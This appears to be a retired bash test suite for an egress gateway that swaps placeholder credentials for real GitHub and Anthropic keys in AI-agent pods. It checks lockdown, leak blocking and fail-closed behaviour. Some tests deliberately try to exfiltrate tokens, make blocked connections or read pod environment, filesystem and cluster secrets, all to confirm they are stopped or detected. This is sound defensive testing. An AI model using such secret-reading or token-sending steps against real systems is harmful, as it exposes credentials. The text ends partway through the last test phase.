#!/usr/bin/env bash
# RETIRED (2026-12-04): the suite is now Go, in test/e2e (make e2e, make e2e-real; docs/guide/08-testing.md).
# Kept as the spike's record, not run or maintained. Every check here exists there under the same ID.
# Spike tests. Usage: ./tests.sh phase1 [phase2 ...]   (see PLAN.md for the test IDs)
# Tests never print the real token. Any check against it reads the token file locally.
set -uo pipefail

NS=angband-spike
EGRESS_NS=angband-spike-egress
POD=${POD:-agent-spike-1}

pass=0; fail=0
PASS() { printf '  \033[32mPASS\033[0m %-4s %s\n' "$1" "$2"; pass=$((pass+1)); }
FAIL() { printf '  \033[31mFAIL\033[0m %-4s %s\n' "$1" "$2"; fail=$((fail+1)); }
in_pod() { kubectl exec -n "$NS" "$POD" -- "$@"; }
gw_logs() { kubectl logs -n "$EGRESS_NS" -l istio=angband-egress --tail=200 2>/dev/null; }

phase1() {
  echo "Phase 1: gateway decrypts and re-encrypts (pod $POD)"

  code=$(in_pod curl -s -o /dev/null -w '%{http_code}' -m 15 https://api.github.com/zen)
  [[ "$code" == 200 ]] && PASS T1a "api.github.com/zen → 200" || FAIL T1a "api.github.com/zen → $code (want 200)"

  issuer=$(in_pod curl -sv -o /dev/null -m 15 https://api.github.com/zen 2>&1 | grep -i 'issuer:' | head -1)
  # The platform's CA (internal/pki: every generation is "Angband CA"); the spike's own was "Angband Spike CA".
  [[ "$issuer" == *"CN=Angband CA"* || "$issuer" == *"CN=Angband Spike CA"* ]] && PASS T1b "pod sees issuer: ${issuer##*CN=}" || FAIL T1b "issuer: ${issuer:-<none>}"

  pod_ip=$(kubectl get pod -n "$NS" "$POD" -o jsonpath='{.status.podIP}')
  sleep 2
  line=$(gw_logs | grep 'api.github.com' | grep '/zen' | tail -1)
  [[ "$line" == *" $pod_ip:"* ]] && PASS T1c "gateway sees downstream = pod IP $pod_ip" \
                                 || FAIL T1c "pod IP $pod_ip not the downstream address in: ${line:-<no log line>}"

  in_pod git ls-remote https://github.com/git/git HEAD >/dev/null 2>&1 \
    && PASS T1d "git ls-remote github.com/git/git" || FAIL T1d "git ls-remote failed"

  # After Envoy retries, the response body no longer carries the TLS reason, so check the gateway log.
  # badssl.com sometimes resets the connection mid-handshake (Broken_pipe): still a 503, but that proves nothing
  # about certificate checks. Retry up to 3 times; pass only on the certificate reason.
  local try
  for try in 1 2 3; do
    code=$(in_pod curl -s -o /dev/null -w '%{http_code}' -m 20 https://expired.badssl.com/)
    sleep 2
    line=$(gw_logs | grep '"expired.badssl.com"' | tail -1)
    [[ "$code" == 503 && "$line" == *CERTIFICATE_VERIFY_FAILED*certificate_has_expired* ]] && break
  done
  if [[ "$code" == 503 && "$line" == *CERTIFICATE_VERIFY_FAILED*certificate_has_expired* ]]; then
    PASS T2 "expired upstream cert rejected (503, gateway log: CERTIFICATE_VERIFY_FAILED / certificate_has_expired; attempt $try)"
  else FAIL T2 "expired.badssl.com → $code after 3 attempts; log: ${line:-<none>}"; fi
}

# expect_blocked ID description cmd... : PASS if the command fails (non-zero exit) inside the pod.
expect_blocked() {
  local id=$1 desc=$2; shift 2
  local out rc; out=$(in_pod "$@" 2>&1); rc=$?
  [[ $rc -ne 0 ]] && PASS "$id" "$desc blocked (exit $rc)" || FAIL "$id" "$desc NOT blocked: $(head -c 120 <<<"$out")"
}

# expect_netblock ID description cmd... : PASS only on curl exit 7 (refused) or 28 (timeout), i.e. a network-level block.
expect_netblock() {
  local id=$1 desc=$2; shift 2
  in_pod "$@" >/dev/null 2>&1; local rc=$?
  [[ $rc -eq 7 || $rc -eq 28 ]] && PASS "$id" "$desc blocked at network level (exit $rc)" || FAIL "$id" "$desc → exit $rc (want 7 or 28)"
}

phase2() {
  echo "Phase 2: lockdown (pod $POD)"
  local gw_ip; gw_ip=$(kubectl get svc angband-egress -n "$EGRESS_NS" -o jsonpath='{.spec.clusterIP}')

  code=$(in_pod curl -s -o /dev/null -w '%{http_code}' -m 15 https://api.github.com/zen)
  [[ "$code" == 200 ]] && PASS T1a "api.github.com/zen still → 200" || FAIL T1a "api.github.com/zen → $code (want 200)"

  # example.com isn't in hostAliases: DNS resolves it, but its real IP is blocked.
  in_pod nslookup example.com >/dev/null 2>&1 && PASS T3- "kube-dns still resolves (precondition)" || FAIL T3- "kube-dns lookup failed"
  # Connection-level checks: use -k and accept only exit 7 (refused) or 28 (timeout). Exit 60 (untrusted cert) would mean the network let it through.
  expect_netblock T3a "https://example.com (real IP)"   curl -sk -o /dev/null -m 8 https://example.com
  # Forced to the gateway: no listener for that SNI → TLS handshake fails.
  out=$(in_pod curl -s -o /dev/null -m 8 --resolve "example.com:443:$gw_ip" https://example.com 2>&1); rc=$?
  [[ $rc -eq 35 ]] && PASS T3b "example.com via gateway → TLS failure (exit 35, no listener for SNI)" \
                   || FAIL T3b "example.com via gateway → exit $rc (want 35)"
  expect_netblock T4a "direct IP https://140.82.112.3"  curl -sk -o /dev/null -m 8 https://140.82.112.3
  # nc -z only opens the TCP connection, so an ssh auth failure can't be mistaken for a block.
  expect_blocked  T4b "TCP to a real GitHub IP :22 (ssh)" nc -z -w 5 140.82.112.3 22
  expect_blocked  T4c "DNS to 8.8.8.8"                    dig +time=3 +tries=1 @8.8.8.8 example.com
  # A gateway port that has a listener (Envoy health, 15021) but isn't allowed by the policy.
  local gw_pod_ip; gw_pod_ip=$(kubectl get pod -n "$EGRESS_NS" -l istio=angband-egress -o jsonpath='{.items[0].status.podIP}')
  expect_netblock T4d "gateway pod health port $gw_pod_ip:15021" curl -s -o /dev/null -m 8 "http://$gw_pod_ip:15021/healthz/ready"
}

REPO=AngbandSpike/angband-spike
# Every angband-authz pod: right after a restart, deploy/… may pick the old, terminating one.
authz_logs() { kubectl logs -n "$EGRESS_NS" -l app=angband-authz --tail=300 --max-log-requests=5 2>/dev/null; }

phase3() {
  echo "Phase 3: ext_authz header substitution (pod $POD)"
  local here; here="$(cd "$(dirname "$0")" && pwd)"

  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -count=1 ./... >/dev/null 2>&1) && PASS T0 "angband-authz unit tests" || FAIL T0 "go test failed"

  # Single quotes: $GITHUB_TOKEN is expanded inside the pod, where it is only the placeholder.
  code=$(in_pod sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 15 -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/repos/'"$REPO")
  [[ "$code" == 200 ]] && PASS T5 "private repo API with placeholder → 200" || FAIL T5 "private repo API → $code (want 200; 401 = header not substituted)"

  code=$(in_pod curl -s -o /dev/null -w '%{http_code}' -m 15 "https://api.github.com/repos/$REPO")
  [[ "$code" == 404 ]] && PASS T5b "same request without credentials → 404 (repo is private)" || FAIL T5b "without credentials → $code (want 404)"

  local ts branch dir; ts=$(date +%Y%m%d-%H%M%S); branch="spike-t6-$ts"; dir="/tmp/repo-$ts"
  if in_pod sh -c "git clone -q https://github.com/$REPO $dir && cd $dir && git switch -q -c $branch \
        && echo 'phase3 $ts' > spike-$ts.txt && git add . && git commit -q -m 'spike T6 $ts' && git push -q origin $branch" >/dev/null 2>&1
  then PASS T6 "git clone + commit + push ($branch) with placeholder credential"
  else FAIL T6 "git clone/push failed"; fi

  in_pod gh repo view "$REPO" --json name -q .name >/dev/null 2>&1 && PASS T7a "gh repo view" || FAIL T7a "gh repo view failed"
  issue=$(in_pod gh issue create -R "$REPO" --title "spike T7 $ts" --body "created through the egress gateway" 2>&1)
  [[ "$issue" == https://github.com/*/issues/* ]] && PASS T7b "gh issue create → $issue" || FAIL T7b "gh issue create: $(head -c 200 <<<"$issue")"
  pr=$(in_pod sh -c "cd $dir && gh pr create -R $REPO --head $branch --title 'spike T7 $ts' --body 'created through the egress gateway'" 2>&1)
  [[ "$pr" == *https://github.com/*/pull/* ]] && PASS T7c "gh pr create → ${pr##*$'\n'}" || FAIL T7c "gh pr create: $(head -c 200 <<<"$pr")"

  # Clean up on GitHub (also through the gateway).
  [[ "$pr" == *pull/* ]] && in_pod gh pr close -R "$REPO" "${pr##*/}" --delete-branch >/dev/null 2>&1
  [[ "$issue" == *issues/* ]] && in_pod gh issue close -R "$REPO" "${issue##*/}" >/dev/null 2>&1

  n=$(authz_logs | grep '"msg":"allow"' | grep -c '"GITHUB_TOKEN"')
  [[ "$n" -gt 0 ]] && PASS T7d "authz logged $n allow decision(s) with secrets=[GITHUB_TOKEN]" || FAIL T7d "no allow+GITHUB_TOKEN lines in authz log"
  hosts=$(authz_logs | grep -o '"host":"[^"]*"' | sort -u | tr '\n' ' ')
  echo "        hosts seen by authz: $hosts"
}

now() { perl -MTime::HiRes=time -e 'printf "%.3f", time'; }
in_pod_as() { local p=$1; shift; kubectl exec -n "$NS" "$p" -- "$@"; }
# code_as POD [curl args...]: HTTP status of a request from POD, using the placeholder Authorization if AUTH=1.
code_as() {
  local p=$1 url=$2
  if [[ "${AUTH:-0}" == 1 ]]; then
    in_pod_as "$p" sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "Authorization: Bearer $GITHUB_TOKEN" '"$url"
  else
    in_pod_as "$p" curl -s -o /dev/null -w '%{http_code}' -m 10 "$url"
  fi
}
ensure_pod() { kubectl get pod -n "$NS" "$1" >/dev/null 2>&1 || "$(dirname "$0")/scripts/render-agent-pod.sh" "$1" "$2" >/dev/null; }

phase4() {
  echo "Phase 4: per-run identity and grants"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  local api="https://api.github.com/repos/$REPO" zen="https://api.github.com/zen"
  ensure_pod agent-spike-1 spike-1; ensure_pod agent-spike-2 spike-2; ensure_pod agent-nolabel ""

  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -count=1 -run 'TestIdentity|TestAuthorize|TestParseGrants' ./... >/dev/null 2>&1) \
    && PASS T10a "unit tests: IP reuse, stale events, policy (T0 subset)" || FAIL T10a "identity/policy unit tests failed"

  c=$(AUTH=1 code_as agent-spike-1 "$api"); [[ $c == 200 ]] && PASS T5  "spike-1 with placeholder → 200" || FAIL T5  "spike-1 → $c (want 200)"
  c=$(AUTH=1 code_as agent-spike-2 "$api"); [[ $c == 403 ]] && PASS T8a "spike-2 (no grant) with placeholder → 403" || FAIL T8a "spike-2 → $c (want 403)"
  c=$(AUTH=1 code_as agent-nolabel "$api"); [[ $c == 403 ]] && PASS T8b "pod without run label → 403" || FAIL T8b "nolabel → $c (want 403)"
  c=$(code_as agent-spike-2 "$zen");        [[ $c == 403 ]] && PASS T8c "spike-2 (no grant) without placeholder → 403" || FAIL T8c "spike-2 /zen → $c (want 403)"

  # T8e: the timing problem at pod start. Measure from Ready to the first 200.
  kubectl delete pod -n "$NS" agent-spike-3 --ignore-not-found --wait=true >/dev/null
  "$here/scripts/render-agent-pod.sh" agent-spike-3 spike-3 >/dev/null
  local t0 first="" tries=0; t0=$(now)
  while :; do
    c=$(code_as agent-spike-3 "$zen"); tries=$((tries+1)); [[ -z "$first" ]] && first=$c
    [[ $c == 200 || $tries -ge 60 ]] && break; sleep 0.5
  done
  local dt; dt=$(awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.1f", b-a}')
  [[ $c == 200 ]] && PASS T8e "new pod: first response $first, first 200 after ${dt}s ($tries tries)" || FAIL T8e "no 200 within 30s (first $first)"

  c=$(code_as agent-spike-3 "$zen");                 [[ $c == 200 ]] && PASS T8d "spike-3 → api.github.com (on its list) → 200" || FAIL T8d "spike-3 /zen → $c"
  c=$(code_as agent-spike-3 "https://httpbin.org/get"); [[ $c == 403 ]] && PASS T8d "spike-3 → httpbin.org (not on its list) → 403" || FAIL T8d "spike-3 httpbin → $c (want 403)"

  # T9: revoke spike-1 and measure until the 403.
  kubectl delete agentgrant spike-1 -n "$NS" >/dev/null   # phase 9: grants are AgentGrants
  t0=$(now); tries=0
  while :; do c=$(AUTH=1 code_as agent-spike-1 "$api"); tries=$((tries+1)); [[ $c == 403 || $tries -ge 60 ]] && break; sleep 0.5; done
  dt=$(awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.1f", b-a}')
  [[ $c == 403 ]] && PASS T9 "grant revoked → 403 after ${dt}s" || FAIL T9 "still $c after 30s"
  kubectl apply -f "$here/manifests/44-agentgrants.yaml" >/dev/null
  tries=0; while :; do c=$(AUTH=1 code_as agent-spike-1 "$api"); tries=$((tries+1)); [[ $c == 200 || $tries -ge 60 ]] && break; sleep 0.5; done
  [[ $c == 200 ]] && PASS T9r "grant restored → 200" || FAIL T9r "after restore → $c"

  # T10b: deleting the pod removes its IP from the identity map.
  local ip3; ip3=$(kubectl get pod -n "$NS" agent-spike-3 -o jsonpath='{.status.podIP}')
  t0=$(now); kubectl delete pod -n "$NS" agent-spike-3 --wait=false >/dev/null; tries=0
  while :; do
    authz_logs | grep '"msg":"pod removed"' | grep -q "\"ip\":\"$ip3\"" && break
    tries=$((tries+1)); [[ $tries -ge 60 ]] && break; sleep 0.5
  done
  dt=$(awk -v a="$t0" -v b="$(now)" 'BEGIN{printf "%.1f", b-a}')
  [[ $tries -lt 60 ]] && PASS T10b "pod removed from identity map ${dt}s after delete ($ip3)" || FAIL T10b "no 'pod removed' for $ip3 within 30s"
}

SECRETS_DIR=${SECRETS_DIR:-$HOME/.config/angband-spike}
TOKEN_FILE=${TOKEN_FILE:-$SECRETS_DIR/github-token}
# Local token files → cluster Secret keys. Checked for leaks only if the file exists.
LEAK_FILES=("$SECRETS_DIR/github-token:GITHUB_TOKEN" "$SECRETS_DIR/anthropic-api-key:ANTHROPIC_API_KEY" "$SECRETS_DIR/github-app.pem:GITHUB_APP_PRIVATE_KEY")
# leaks: reads stdin and counts lines containing any real secret (raw, or GitHub's Basic-auth encoding).
# Compared locally: secrets never go on a command line or into a pod.
leaks() {
  local pats f; pats=$(mktemp); chmod 600 "$pats"
  for entry in "${LEAK_FILES[@]}"; do
    f=${entry%%:*}; [[ -s "$f" ]] || continue
    if [[ $f == *.pem ]]; then
      # A PEM key spans lines: match any of its base64 lines (not the BEGIN/END markers, nor short last lines).
      tr -d '\r' < "$f" | grep -v -e '^-----' | awk 'length($0) >= 40' >> "$pats"
    else
      { tr -d '\r\n' < "$f"; echo; } >> "$pats"
    fi
  done
  [[ -s "$TOKEN_FILE" ]] && printf 'x-access-token:%s' "$(tr -d '\r\n' < "$TOKEN_FILE")" | base64 >> "$pats"
  # An empty pattern would match every line: refuse to run with one.
  grep -qx '' "$pats" && { echo "leaks: empty pattern" >&2; rm -f "$pats"; echo 999999; return 0; }
  grep -c -F -f "$pats"; rm -f "$pats"; return 0
}
# leak_controls: for every secret loaded in the cluster, the detector must find it (otherwise T15/T16 are meaningless).
leak_controls() {
  local entry f key ctl ok=0
  for entry in "${LEAK_FILES[@]}"; do
    f=${entry%%:*}; key=${entry##*:}
    [[ $(kubectl get secret angband-real-secrets -n "$EGRESS_NS" -o go-template="{{if index .data \"$key\"}}y{{end}}") == y ]] || continue
    [[ -s "$f" ]] || { FAIL T15- "$key is in the cluster but $f is missing: can't check it for leaks"; ok=1; continue; }
    ctl=$(kubectl get secret angband-real-secrets -n "$EGRESS_NS" -o go-template="{{index .data \"$key\" | base64decode}}" | leaks)
    [[ $ctl -ge 1 ]] && PASS T15- "leak detector finds the deployed $key (check passed)" \
                     || { FAIL T15- "detector doesn't match the cluster's $key"; ok=1; }
  done
  return $ok
}

phase5() {
  echo "Phase 5: leaks, reflection, failure, logs (pod $POD)"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  local api="https://api.github.com/repos/$REPO"
  [[ $(tr -d '\r\n' < "$TOKEN_FILE" | wc -c) -ge 20 ]] || { FAIL T15 "token file $TOKEN_FILE missing or too short"; return; }
  leak_controls || return

  # T11: spike-1 may reach httpbin.org (on its list), but GITHUB_TOKEN may not go there → leak 403.
  c=$(AUTH=1 code_as "$POD" https://httpbin.org/headers); sleep 2
  local alog; alog=$(authz_logs | grep '"msg":"deny"' | grep '"host":"httpbin.org"' | grep '"leak":true' | tail -1)
  local glog; glog=$(gw_logs | grep '"httpbin.org"' | tail -1)
  if [[ $c == 403 && "$alog" == *"not allowed for host httpbin.org"* && "$glog" == *UAEX* ]]; then
    PASS T11 "placeholder to httpbin.org → 403 leak; gateway flag UAEX (denied by ext_authz, upstream never contacted)"
  else FAIL T11 "httpbin.org → $c; authz: ${alog:-<none>}; gw: ${glog:-<none>}"; fi

  # T12: placeholder in a header that isn't an allowed surface.
  c=$(in_pod sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "X-Foo: $GITHUB_TOKEN" https://api.github.com/zen'); sleep 1
  alog=$(authz_logs | grep '"msg":"deny"' | grep 'not allowed in header x-foo' | tail -1)
  [[ $c == 403 && -n "$alog" ]] && PASS T12 "placeholder in X-Foo → 403 leak (header not an allowed surface)" || FAIL T12 "X-Foo → $c; authz: ${alog:-<none>}"

  # T13: reflection. Put the placeholder in an issue body, read it back: it must be the literal placeholder.
  local issue body
  issue=$(in_pod sh -c 'gh issue create -R '"$REPO"' --title "spike T13 reflection" --body "$GITHUB_TOKEN"' 2>&1)
  body=$(in_pod gh issue view -R "$REPO" "${issue##*/}" --json body -q .body 2>&1)
  local hits; hits=$(printf '%s\n%s\n' "$body" "$(in_pod gh api "repos/$REPO/issues/${issue##*/}" 2>&1)" | leaks)
  if [[ "$body" == "ANGBAND_PH_GITHUB_TOKEN" && "$hits" == 0 ]]; then PASS T13 "issue body is the literal placeholder; real token not reflected"
  else FAIL T13 "issue body: $(head -c 60 <<<"$body") (token hits: $hits)"; fi
  [[ "$issue" == *issues/* ]] && in_pod gh issue close -R "$REPO" "${issue##*/}" >/dev/null 2>&1

  # T15: the real token is nowhere in the agent pod (compared locally).
  hits=$( { in_pod env; in_pod cat /proc/1/environ | tr '\0' '\n'; } 2>/dev/null | leaks)
  [[ $hits == 0 ]] && PASS T15a "pod environment (env + /proc/1/environ): no token" || FAIL T15a "token found in pod env ($hits)"
  hits=$(kubectl exec -n "$NS" "$POD" -- tar cf - -C / etc home tmp usr var 2>/dev/null | tar xOf - 2>/dev/null | leaks)
  [[ $hits == 0 ]] && PASS T15b "pod filesystem (etc home tmp usr var): no token" || FAIL T15b "token found in pod filesystem ($hits)"
  hits=$(kubectl get pod -n "$NS" "$POD" -o yaml | leaks)
  [[ $hits == 0 ]] && PASS T15c "pod spec: no token" || FAIL T15c "token found in pod spec"
  local nsec; nsec=$(kubectl get secrets -n "$NS" --no-headers 2>/dev/null | wc -l | tr -d ' ')
  [[ $nsec == 0 ]] && PASS T15d "no Secret objects in $NS" || FAIL T15d "$nsec Secret(s) in $NS"

  # T16: logs never contain the token; substitutions are logged as (run, host, secret). The OpenTelemetry
  # Collector's log too, if there is one: it prints what it receives over OTLP (counts only, unless its debug
  # exporter is at "detailed", as for phase 4b's leak run).
  hits=$( { kubectl logs -n "$EGRESS_NS" -l istio=angband-egress --tail=-1; kubectl logs -n "$EGRESS_NS" -l app=angband-authz --tail=-1
            kubectl logs -n "${MONITORING_NS:-monitoring}" deploy/otel-collector-opentelemetry-collector --tail=-1; } 2>/dev/null | leaks)
  [[ $hits == 0 ]] && PASS T16a "gateway + authz (+ collector) logs: no token (raw or Basic-encoded)" || FAIL T16a "token found in logs ($hits lines)"
  local n; n=$(authz_logs | grep '"msg":"allow"' | grep '"agent":"spike-1"' | grep -c '"secrets":\["GITHUB_TOKEN"\]')
  [[ $n -gt 0 ]] && PASS T16b "authz logs (run=spike-1, host, secrets=[GITHUB_TOKEN]) per substitution ($n lines)" || FAIL T16b "no attributed allow lines"

  # T14 runs last: scaling authz to 0 deletes its pod and its logs, which T16 must read first.
  # T14: authz down → fail closed.
  kubectl scale deploy/angband-authz -n "$EGRESS_NS" --replicas=0 >/dev/null
  kubectl wait --for=delete pod -l app=angband-authz -n "$EGRESS_NS" --timeout=60s >/dev/null 2>&1
  c=$(AUTH=1 code_as "$POD" "$api"); local c2; c2=$(code_as "$POD" https://api.github.com/zen)
  [[ $c != 200 && $c2 != 200 && $c != 000 ]] && PASS T14 "authz down → denied ($c with placeholder, $c2 without), nothing forwarded" \
                                          || FAIL T14 "authz down → $c / $c2 (must not be 200)"
  kubectl scale deploy/angband-authz -n "$EGRESS_NS" --replicas=1 >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null
  local tries=0; while :; do c=$(AUTH=1 code_as "$POD" "$api"); tries=$((tries+1)); [[ $c == 200 || $tries -ge 40 ]] && break; sleep 0.5; done
  [[ $c == 200 ]] && PASS T14r "authz back → 200" || FAIL T14r "authz back → $c"

  # Exit criterion: standard Istio only.
  n=$(kubectl get envoyfilter,wasmplugin -A --no-headers 2>/dev/null | wc -l | tr -d ' ')
  [[ $n == 0 ]] && PASS T17 "no EnvoyFilter / WasmPlugin in the cluster" || FAIL T17 "$n EnvoyFilter/WasmPlugin found"
}

AV="anthropic-version: 2026-10-21"
MODEL=claude-haiku-5-5
# anth POD PATH JSON [extra curl args]: POST to api.anthropic.com from POD with the placeholder key (AUTHH=0 → no key).
anth() {
  local p=$1 path=$2 body=$3; shift 3
  local key='-H "x-api-key: $ANTHROPIC_API_KEY"'; [[ "${AUTHH:-1}" == 0 ]] && key=""
  in_pod_as "$p" sh -c "printf '%s' '$body' | curl -s -m ${CT:-60} $key -H '$AV' -H 'content-type: application/json' --data-binary @- $* https://api.anthropic.com$path"
}

phase6a() {
  echo "Phase 6a: Anthropic API key (static) and the claude harness (pod $POD)"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  local small='{"model":"'$MODEL'","messages":[{"role":"user","content":"hello"}]}'

  out=$(anth "$POD" /v1/messages/count_tokens "$small" -w '"\n%{http_code}"')
  [[ ${out##*$'\n'} == 200 && $out == *input_tokens* ]] && PASS T20 "count_tokens with placeholder key → 200 (${out%%$'\n'*})" || FAIL T20 "count_tokens → $(tail -c 200 <<<"$out")"
  c=$(AUTHH=0 anth "$POD" /v1/messages/count_tokens "$small" -o /dev/null -w '%{http_code}')
  [[ $c == 401 ]] && PASS T20b "same request without key → 401" || FAIL T20b "without key → $c (want 401)"

  out=$(anth "$POD" /v1/messages '{"model":"'$MODEL'","max_tokens":64,"stream":true,"messages":[{"role":"user","content":"Reply with: ok"}]}')
  [[ $out == *"event: message_stop"* ]] && PASS T21 "streamed /v1/messages ends with message_stop" || FAIL T21 "stream: $(tail -c 200 <<<"$out")"

  t=$(anth "$POD" /v1/messages '{"model":"'$MODEL'","max_tokens":800,"stream":true,"messages":[{"role":"user","content":"Count from 1 to 200, separated by spaces. Output only the numbers."}]}' -o /dev/null -w '"%{time_starttransfer} %{time_total}"')
  read -r ttfb total <<<"$t"
  awk -v a="$ttfb" -v b="$total" 'BEGIN{exit !(b>1 && a<0.5*b)}' && PASS T21b "not buffered: first byte ${ttfb}s, total ${total}s" || FAIL T21b "first byte ${ttfb}s vs total ${total}s (want < half, total > 1s)"

  out=$(CT=180 anth "$POD" /v1/messages '{"model":"'$MODEL'","max_tokens":12000,"stream":true,"messages":[{"role":"user","content":"Write the numbers from one to two thousand in English words, one per line. Output only the list."}]}' -w '"\nTOTAL %{time_total}"')
  total=${out##*TOTAL }
  if [[ $out == *"event: message_stop"* ]] && awk -v b="$total" 'BEGIN{exit !(b>20)}'; then PASS T22 "long stream completed after ${total}s (> 20 s)"
  elif [[ $out == *"event: message_stop"* ]]; then FAIL T22 "inconclusive: the stream only lasted ${total}s (need > 20 s)"
  else FAIL T22 "long stream cut after ${total}s: $(tail -c 200 <<<"${out%TOTAL*}")"; fi

  c=$(in_pod sh -c 'yes "lorem ipsum dolor sit amet" | tr "\\n" " " | head -c 700000 > /tmp/big.txt
       { printf "{\"model\":\"'$MODEL'\",\"messages\":[{\"role\":\"user\",\"content\":\""; cat /tmp/big.txt; printf "\"}]}"; } > /tmp/big.json
       curl -s -m 120 -o /tmp/big.out -w "%{http_code} %{size_upload}" -H "x-api-key: $ANTHROPIC_API_KEY" -H "'"$AV"'" -H "content-type: application/json" --data-binary @/tmp/big.json https://api.anthropic.com/v1/messages/count_tokens')
  [[ ${c%% *} == 200 ]] && PASS T23 "large prompt (${c##* } bytes) to count_tokens → 200" || FAIL T23 "large prompt → $c"

  local dir="/tmp/claude-$(date +%s)"
  out=$(in_pod sh -c "mkdir -p $dir && cd $dir && claude -p 'Reply with exactly: angband-ok' --model $MODEL --debug 2>$dir/debug.log")
  [[ $out == *angband-ok* ]] && PASS T24 "claude -p → '$out'" || FAIL T24 "claude -p → $(head -c 200 <<<"$out") | $(in_pod tail -c 300 $dir/debug.log 2>/dev/null)"
  hosts=$(in_pod sh -c "grep -Eo 'https?://[a-zA-Z0-9.-]+' $dir/debug.log | sort -u | tr '\n' ' '")
  others=$(tr ' ' '\n' <<<"$hosts" | grep -v -E '^https?://api\.anthropic\.com$' | grep . | tr '\n' ' ')
  [[ -z "$others" ]] && PASS T24b "claude only contacted api.anthropic.com" || FAIL T24b "claude tried other hosts: $others"

  out=$(in_pod sh -c "mkdir -p $dir/t25 && cd $dir/t25 && claude -p 'Create a file named hello.txt whose entire content is the single word angband.' --model $MODEL --allowedTools Write --permission-mode acceptEdits >/dev/null 2>&1; cat hello.txt 2>/dev/null")
  [[ $out == *angband* ]] && PASS T25 "agentic claude run wrote hello.txt ('$out')" || FAIL T25 "hello.txt: '${out:-<missing>}'"

  c=$(in_pod sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "x-api-key: $ANTHROPIC_API_KEY" https://api.github.com/zen')
  [[ $c == 403 ]] && PASS T26a "Anthropic placeholder to api.github.com → 403 leak" || FAIL T26a "→ $c (want 403)"
  c=$(in_pod sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "x-api-key: $GITHUB_TOKEN" -H "'"$AV"'" https://api.anthropic.com/v1/models')
  [[ $c == 403 ]] && PASS T26b "GitHub placeholder in x-api-key to api.anthropic.com → 403 leak" || FAIL T26b "→ $c (want 403)"
  c=$(in_pod sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "Authorization: Bearer $ANTHROPIC_API_KEY" -H "'"$AV"'" https://api.anthropic.com/v1/models')
  [[ $c == 403 ]] && PASS T26c "Anthropic placeholder in Authorization → 403 leak (not an allowed header)" || FAIL T26c "→ $c (want 403)"
  sleep 1
  n=$(authz_logs | grep '"msg":"deny"' | grep '"leak":true' | grep -c -E 'ANTHROPIC_API_KEY not allowed|GITHUB_TOKEN not allowed for host api.anthropic.com')
  [[ $n -ge 3 ]] && PASS T26- "authz logged all three as leaks ($n)" || FAIL T26- "only $n leak lines for T26a-c"
  # T27 = T15/T16 with both keys: run "./tests.sh phase6a phase5" (phase5's leak checks cover every loaded key).
}

# bearer POD PATH [curl args]: count_tokens-style POST with Authorization: Bearer <federated placeholder>.
bearer_code() {
  local p=$1 body='{"model":"'$MODEL'","messages":[{"role":"user","content":"hello"}]}'
  in_pod_as "$p" sh -c "printf '%s' '$body' | curl -s -o /dev/null -w '%{http_code}' -m 30 -H \"Authorization: Bearer \$ANTHROPIC_AUTH_TOKEN\" -H '$AV' -H 'content-type: application/json' --data-binary @- https://api.anthropic.com/v1/messages/count_tokens"
}
minted() { authz_logs | grep '"msg":"federated token minted"' | grep -c '"secret":"ANTHROPIC_FEDERATED"'; }

phase6b() {
  echo "Phase 6b: workload identity federation (no stored Anthropic key)"
  local here; here="$(cd "$(dirname "$0")" && pwd)"
  (cd "$here/angband-authz" && OVERRIDE_GH_APP_SIGNER= go test -race -count=1 -run 'TestWIF|TestBothSources' ./... >/dev/null 2>&1) \
    && PASS T30 "unit tests: exchange, cache, refresh with a fresh SA token, one exchange at a time, fails closed, both sources" \
    || FAIL T30 "WIF unit tests failed"
  [[ -f "$here/wif.env" ]] || { FAIL T31 "wif.env missing: run scripts/wif-setup.sh first (see PLAN.md phase 6b)"; return; }
  "$here/scripts/render-grants.sh" | kubectl apply -f - >/dev/null
  # Start with no cached federated token, so T31 sees a real exchange.
  kubectl rollout restart deploy/angband-authz -n "$EGRESS_NS" >/dev/null
  kubectl rollout status deploy/angband-authz -n "$EGRESS_NS" --timeout=120s >/dev/null; sleep 3
  "$here/scripts/render-agent-pod.sh" agent-spike-4 spike-4 wif >/dev/null
  sleep 2

  local before; before=$(minted)
  c=$(bearer_code agent-spike-4); sleep 1
  [[ $(minted) -gt $before ]] && PASS T31 "authz exchanged its SA token for a federated access token ($(authz_logs | grep '"federated token minted"' | tail -1 | grep -o '"expires_in_s":[0-9]*'))" \
                              || FAIL T31 "no token exchange logged; last authz deny: $(authz_logs | grep '"msg":"deny"' | tail -1 | head -c 300)"
  [[ $c == 200 ]] && PASS T32 "count_tokens with the federated placeholder → 200" || FAIL T32 "count_tokens → $c"

  out=$(in_pod_as agent-spike-4 sh -c "env | grep -c '^ANTHROPIC_API_KEY=' ; mkdir -p /tmp/c33 && cd /tmp/c33 && claude -p 'Reply with exactly: angband-wif-ok' --model $MODEL 2>&1")
  [[ $out == 0*angband-wif-ok* ]] && PASS T33 "claude -p on federation only (no ANTHROPIC_API_KEY in the pod) → angband-wif-ok" || FAIL T33 "claude: $(head -c 200 <<<"$out")"

  # T35: both sources at the same time, each run limited to its own secret.
  c1=$(anth "$POD" /v1/messages/count_tokens '{"model":"'$MODEL'","messages":[{"role":"user","content":"hi"}]}' -o /dev/null -w '%{http_code}')
  c2=$(bearer_code agent-spike-4)
  c3=$(in_pod_as agent-spike-4 sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "x-api-key: ANGBAND_PH_ANTHROPIC_API_KEY" -H "'"$AV"'" https://api.anthropic.com/v1/models')
  c4=$(in_pod sh -c 'curl -s -o /dev/null -w "%{http_code}" -m 10 -H "Authorization: Bearer ANGBAND_PH_ANTHROPIC_FEDERATED" -H "'"$AV"'" https://api.anthropic.com/v1/models')
